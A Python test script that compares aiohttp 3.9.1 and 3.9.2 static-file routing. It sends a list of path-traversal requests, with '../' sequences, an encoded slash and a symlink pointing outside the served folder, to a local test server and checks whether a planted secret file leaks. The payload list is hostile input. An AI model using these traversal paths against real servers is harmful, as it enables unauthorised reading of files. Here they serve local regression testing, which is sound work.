#!/usr/bin/env python3
"""Find inputs where aiohttp 3.9.1 and 3.9.2 static routing differ.
Usage: discriminator.py  (runs both installed trees via PYTHONPATH)"""
import asyncio
import sys
import tempfile
from pathlib import Path

from aiohttp import web
from aiohttp.test_utils import TestClient, TestServer

PATHS = [
    "/st/leak/../secret.txt",
    "/st/inner/../../secret.txt",
    "/st/alias/../index.html",
    "/st/./../secret.txt",
    "/st/inner/../..%2Fsecret.txt",
    "/st/leak/x/../../../secret.txt",
    "/st/a/../leak",
]


async def probe():
    base = Path(tempfile.mkdtemp())
    secret = base / "secret.txt"
    secret.write_text("TOPSECRET")
    st = base / "static"
    st.mkdir()
    (st / "index.html").write_text("ok")
    inner = st / "inner"
    inner.mkdir()
    (inner / "page.html").write_text("inner")
    (st / "leak").symlink_to(secret)          # symlink -> outside
    (st / "alias").symlink_to("inner/page.html")
    app = web.Application()
    app.router.add_static("/st", st, follow_symlinks=True)
    c = TestClient(TestServer(app))
    await c.start_server()
    out = {}
    for p in PATHS:
        try:
            r = await c.get(p)
            b = await r.text()
            out[p] = (r.status, "TOPSECRET" in b)
        except Exception as e:
            out[p] = ("exc", type(e).__name__)
    await c.close()
    return out


res = asyncio.run(probe())
for p, v in res.items():
    print(f"{p:38} -> {v}")
